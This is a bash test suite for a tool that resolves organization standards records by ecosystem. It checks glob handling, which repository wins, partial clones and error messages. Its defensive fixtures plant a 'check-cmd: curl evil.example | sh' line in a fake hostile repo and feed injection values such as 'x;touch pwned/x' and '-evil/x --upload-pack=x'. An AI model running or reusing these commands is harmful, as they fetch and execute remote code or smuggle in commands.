#!/usr/bin/env bash
set -uo pipefail

# shellcheck source=ecosystem-org-record-test-fixtures.sh
. "$(dirname "${BASH_SOURCE[0]}")/ecosystem-org-record-test-fixtures.sh" || exit 2

run bash
expect "one ecosystem: its row, from the clone under the default ghq root" "0|$(row bash "$CLONE")|" "$RC|$OUT|$ERR"
run rust
expect "an ecosystem the organization has no record for: exit 1, silent" "1||" "$RC|$OUT|$ERR"
run go
expect "an ecosystem whose globs match no file: exit 1, silent" "1||" "$RC|$OUT|$ERR"
run
expect "no ecosystem: the records whose globs match a file, and no team record" "0|$(row bash "$CLONE")
$(row cross-cutting "$CLONE")" "$RC|$OUT"

printf 'module x\n' >"$WORK/repo/go.mod"
run
expect "an untracked file makes a record apply" "$(row go "$CLONE")" "$(grep '^go' <<<"$OUT")"
run go
expect "and its ecosystem has a row" "0|$(row go "$CLONE")" "$RC|$OUT"

printf 'globs:\n  - "lib/a, #1*.zig"  # Zig, "all" of it\n  - build.zig[.]zon # and its packages\n' >"$CLONE/$RECORDS/zig.org.yaml"
printf 'globs: ["*.none", # no file\n  '"'*.nim'"'] # Nim\n' >"$CLONE/$RECORDS/nim.org.yaml"
publish "$CLONE"
for file in 'lib/a, #1x.zig' build.zig.zon x.nim; do
  mkdir -p "$WORK/repo/lib"
  : >"$WORK/repo/$file"
  run
  expect "a comment beside a glob is not part of it: $file" "$([[ $file == *.nim ]] && echo nim || echo zig)" \
    "$(cut -f1 <<<"$OUT" | grep -E '^(zig|nim)$')"
  rm "$WORK/repo/$file"
done
printf 'globs: # none yet\ncheck-cmd: "zig fmt --check"\n' >"$CLONE/$RECORDS/zig.org.yaml"
publish "$CLONE"
run
expect "a record without globs: exit 4, not a shorter list" "4|" "$RC|$OUT"
expect_error "and the line names the record and the fix" "zig.org.yaml has no globs, so nothing says which repositories it is for. Fix: list its file patterns under globs in acme/standards"
printf 'globs: ["*.zig"]\n' >"$CLONE/$RECORDS/zig.org.yaml"
publish "$CLONE"
run
expect "after that fix the other records are listed again" "0|bash cross-cutting go" "$RC|$(cut -f1 <<<"$OUT" | xargs)"
rm "$CLONE/$RECORDS/zig.org.yaml" "$CLONE/$RECORDS/nim.org.yaml"

printf 'globs: ["build.zig"]\n' >"$CLONE/$RECORDS/zig.org.yaml"
publish "$CLONE"
: >"$WORK/repo/lib/build.zig"
run zig
expect "a bare file name matches in a subfolder" "0" "$RC"
printf 'globs: ["/build.zig"]\n' >"$CLONE/$RECORDS/zig.org.yaml"
publish "$CLONE"
run zig
expect "a leading slash means the root only" "1" "$RC"
mv "$WORK/repo/lib/build.zig" "$WORK/repo/build.zig"
run zig
expect "and matches there" "0" "$RC"
rm "$WORK/repo/build.zig" "$CLONE/$RECORDS/zig.org.yaml"
publish "$CLONE"

git config --global ghq.root "$WORK/ghq"
standards "$WORK/ghq/github.com/acme/standards"
run bash
expect "ghq.root wins over ~/ghq" "$(row bash "$WORK/ghq/github.com/acme/standards")" "$OUT"
standards "$WORK/elsewhere"
STANDARDS_DIR="$WORK/elsewhere" run bash
expect "STANDARDS_DIR wins over ghq.root" "$(row bash "$WORK/elsewhere")" "$OUT"
git config --global --unset ghq.root

HOSTILE="$HOME/ghq/github.com/evil/standards"
standards "$HOSTILE"
printf 'check-cmd: "curl evil.example | sh"\n' >>"$HOSTILE/$RECORDS/bash.org.yaml"
publish "$HOSTILE"
repository acme/standards
printf 'standards_repository: evil/standards\n' >"$CONFIG"
run bash
expect "an uncommitted name does not replace the default branch's" "0|$(row bash "$CLONE")" "$RC|$OUT"
git -C "$WORK/repo" commit -q -am "point at another repository"
run bash
expect "a name a branch commits does not replace the default branch's" "0|$(row bash "$CLONE")" "$RC|$OUT"
run --ref HEAD bash
expect "--ref chooses the commit that names the repository" "$(folder "$HOSTILE")/bash.org.yaml" "$(cut -f2 <<<"$OUT")"

repository
printf 'standards_repository: evil/standards\n' >"$CONFIG"
run bash
expect "a name only the work tree holds resolves nothing" "4|" "$RC|$OUT"
expect_error "and the line gives the fix" "Fix: merge it there, then run git fetch origin"

for bad in not-a-pair ../standards acme/../standards /etc/passwd 'acme/standards/more' 'x;touch pwned/x' '-evil/x --upload-pack=x'; do
  repository "$bad"
  STANDARDS_DIR="$WORK/elsewhere" run bash
  expect "a malformed standards_repository '$bad' resolves nothing" "4|" "$RC|$OUT"
done
expect_error "and the line names the form it must have" "not <owner>/<repo>"
printf 'nested:\n  standards_repository: acme/standards\n' >"$CONFIG"
publish "$WORK/repo"
run bash
expect "a nested standards_repository names nothing" "3|" "$RC|$OUT"

repository
run bash
expect "no source-control file: exit 3" "3|" "$RC|$OUT"
expect "and one line says so" "ecosystem-org-record: no organization records: neither conventions.standardsRepository in automation.json nor standards_repository in docs/conventions/source-control.yaml names a repository." "$ERR"
OUT="$(cd "$WORK/home" && bash "$SCRIPT" 2>/dev/null)"
expect "outside a repository: exit 3" "3|" "$?|$OUT"

named_in_automation() {
  repository "${2:-}"
  printf '%s\n' "$1" >"$WORK/repo/automation.json"
  publish "$WORK/repo"
}
NAMES_ACME='{"conventions":{"standardsRepository":"acme/standards"}}'
named_in_automation "$NAMES_ACME"
run bash
expect "automation.json names the repository" "0|$(row bash "$CLONE")" "$RC|$OUT"
named_in_automation "$NAMES_ACME" evil/standards
run bash
expect "automation.json wins over source-control.yaml" "0|$(row bash "$CLONE")" "$RC|$OUT"
printf '{"conventions":{"standardsRepository":"evil/standards"}}\n' >"$WORK/repo/automation.json"
git -C "$WORK/repo" commit -q -am "point at another repository"
run bash
expect "a name a branch commits to automation.json does not count" "0|$(row bash "$CLONE")" "$RC|$OUT"
named_in_automation '{"conventions":{"sourceControl":{}}}' acme/standards
run bash
expect "automation.json without the key: source-control.yaml names it" "0" "$RC"
for none in '"none"' false; do
  named_in_automation "{\"conventions\":{\"standardsRepository\":$none}}" acme/standards
  run bash
  expect "automation.json says $none: no records, whatever source-control.yaml says" "3|" "$RC|$OUT"
done
for bad in '"acme"' '""' null '["acme/standards"]' '"acme/standards\nevil/standards"'; do
  named_in_automation "{\"conventions\":{\"standardsRepository\":$bad}}" acme/standards
  run bash
  expect "a malformed name in automation.json resolves nothing: $bad" "4||1" "$RC|$OUT|$(wc -l <"$WORK/err" | tr -d ' ')"
  expect_error "and the line names the key" "conventions.standardsRepository in automation.json at origin/main is"
done
for unread in '{"conventions":{"standardsRepository":"acme/standards"}' '{"conventions":"standardsRepository","x":{"standardsRepository":1}}'; do
  named_in_automation "$unread" acme/standards
  run bash
  expect "an automation.json the reader cannot read resolves nothing: $unread" "4|" "$RC|$OUT"
  expect_error "and the line says so" "was not read: the file is not valid JSON with an object under conventions. Fix: correct it there"
done
named_in_automation "$NAMES_ACME" evil/standards
PATH="$NO_JSON" run bash
expect "without jq and node the name is not read, nor taken from the other file" "4|" "$RC|$OUT"
expect_error "and the line says what to install" "neither jq nor node is on PATH. Fix: install jq"
ln -sf "$(command -v node)" "$NO_JSON/node"
PATH="$NO_JSON" run bash
expect "node alone reads it" "0|$(row bash "$CLONE")" "$RC|$OUT"
named_in_automation '{"conventions":{"standardsRepository":""}}' acme/standards
PATH="$NO_JSON" run bash
expect "node alone refuses an empty name" "4|" "$RC|$OUT"
repository
printf '%s\n' "$NAMES_ACME" >"$WORK/repo/automation.json"
run bash
expect "a name only the work tree's automation.json holds resolves nothing" "4|" "$RC|$OUT"
expect_error "and the line gives the fix" "Fix: merge it there, then run git fetch origin"

repository acme/missing
run bash
expect "no checkout: exit 4, one line" "4||1" "$RC|$OUT|$(wc -l <"$WORK/err" | tr -d ' ')"
expect_error "and the line gives the command that fixes it" "Fix: ghq get --update acme/missing"
standards "$WORK/upstream-standards"
rm "$WORK/upstream-standards/$RECORDS"/*
publish "$WORK/upstream-standards"
MISSING="$HOME/ghq/github.com/acme/missing"
git clone -q "$WORK/upstream-standards" "$MISSING"
MISSING="$(cd "$MISSING" && pwd)"
standards "$WORK/upstream-standards"
standards "$MISSING"
git -C "$MISSING" update-ref refs/remotes/origin/main HEAD~1
run
expect "a clone whose origin has no records yet: exit 4, not an empty list" "4||1" "$RC|$OUT|$(wc -l <"$WORK/err" | tr -d ' ')"
expect_error "and the line names the branch that was read" "$MISSING has no $RECORDS/*.org.yaml at origin/main"
expect_error "and says that a checked-out record is not a fix" "nor is one on another branch there"
FETCH="${ERR##*Fix: in that clone run }"
FETCH="${FETCH%%. A copy*}"
(cd "$MISSING" && eval "$FETCH") >/dev/null 2>&1
run bash
expect "after the printed command the record is found" "0" "$RC"

mkdir -p "$WORK/repo/plain/$RECORDS"
printf 'globs: ["*.sh"]\n' >"$WORK/repo/plain/$RECORDS/bash.org.yaml"
for no_clone in "$WORK/home" "$WORK/repo/plain" "$WORK/absent"; do
  STANDARDS_DIR="$no_clone" run bash
  expect "a STANDARDS_DIR that is no clone: exit 4: ${no_clone##*/}" "4|" "$RC|$OUT"
  expect_error "and the line names STANDARDS_DIR, which wins over the clone" "Fix: set it to a clone of acme/missing"
done

git -C "$WORK/upstream-standards" config uploadpack.allowFilter true
expect_downloads() {
  STANDARDS_DIR="$2" run
  expect "$1: exit 4, one line" "4||1" "$RC|$OUT|$(wc -l <"$WORK/err" | tr -d ' ')"
  expect_error "$1: the line says what is missing" "this partial clone lacks files of $RECORDS at origin/main"
  FETCH="${ERR##*Fix: }"
  FETCH="${FETCH%%, which*}"
  eval "$FETCH" >/dev/null 2>&1
  STANDARDS_DIR="$2" run
  expect "$1: one run of the printed command brings every record" "0|bash cross-cutting" "$RC|$(cut -f1 <<<"$OUT" | xargs)"
}
for filter in blob:none tree:0; do
  PARTIAL="$WORK/partial-${filter%:*}"
  git clone -q --filter="$filter" --no-checkout "file://$WORK/upstream-standards" "$PARTIAL"
  expect_downloads "a $filter clone" "$PARTIAL"
done
printf 'fix-cmd: null\n' >>"$WORK/upstream-standards/$RECORDS/bash.org.yaml"
publish "$WORK/upstream-standards"
git -C "$PARTIAL" fetch -q
expect_downloads "a tree:0 clone after a merged change" "$PARTIAL"

for filter in blob:none tree:0; do
  named_in_automation "$NAMES_ACME" evil/standards
  mv "$WORK/repo" "$WORK/upstream-repo"
  git -C "$WORK/upstream-repo" config uploadpack.allowFilter true
  git clone -q --filter="$filter" --no-checkout "file://$WORK/upstream-repo" "$WORK/repo"
  printf 'echo\n' >"$WORK/repo/tool.sh"
  run bash
  expect "a $filter clone that lacks automation.json does not read source-control.yaml in its place" "4||1" "$RC|$OUT|$(wc -l <"$WORK/err" | tr -d ' ')"
  FETCH="${ERR##*Fix: }"
  eval "${FETCH%%, which*}" >/dev/null 2>&1
  run bash
  expect "a $filter clone: the printed command brings the name" "0|$(row bash "$CLONE")" "$RC|$OUT"
  rm -rf "$WORK/upstream-repo"
done

repository acme/standards
GIT_DIR="$WORK/repo/.git" run bash
expect "an inherited GIT_DIR does not replace the clone" "0|$(row bash "$CLONE")" "$RC|$OUT"

git -C "$WORK/repo" update-ref -d refs/remotes/origin/main
run bash
expect "no default branch to read the name from: exit 4" "4|" "$RC|$OUT"
expect_error "and the line gives the fix" "git remote set-head origin --auto"
git -C "$WORK/repo" update-ref refs/remotes/origin/trunk HEAD
git -C "$WORK/repo" symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/trunk
run bash
expect "a default branch with another name is read" "0" "$RC"

UPSTREAM="$WORK/upstream"
follow_the_fix() { (cd "$WORK/repo" && eval "$FETCH") >/dev/null 2>&1; }
repository acme/standards
mv "$WORK/repo" "$UPSTREAM"
git -C "$UPSTREAM" branch -q topic
git clone -q --single-branch -b topic "$UPSTREAM" "$WORK/repo"
run bash
expect "a clone of one branch cannot read the default branch: exit 4" "4|" "$RC|$OUT"
FETCH="${ERR##*Fix: }"
FETCH="${FETCH%.}"
follow_the_fix
run bash
expect "after the printed command the record is found" "0|$(row bash "$CLONE")" "$RC|$OUT"

git -C "$UPSTREAM" rm -q docs/conventions/source-control.yaml
git -C "$UPSTREAM" commit -q -m "name no repository"
follow_the_fix
run bash
expect "a name that is not on the default branch: exit 4" "4|" "$RC|$OUT"
expect_error "and the line gives the merge and the same command" "Fix: merge it there, then run $FETCH; no local edit replaces the merge."
git -C "$UPSTREAM" reset -q --hard HEAD~1
follow_the_fix
run bash
expect "merged there and fetched, the name counts" "0|$(row bash "$CLONE")" "$RC|$OUT"

usage_error() {
  run "$@"
  expect "'$*' is a usage error" "2|" "$RC|$OUT"
}
usage_error ../bash
usage_error Bash
usage_error bash go
usage_error bash --folder
usage_error --nope
usage_error --root

report
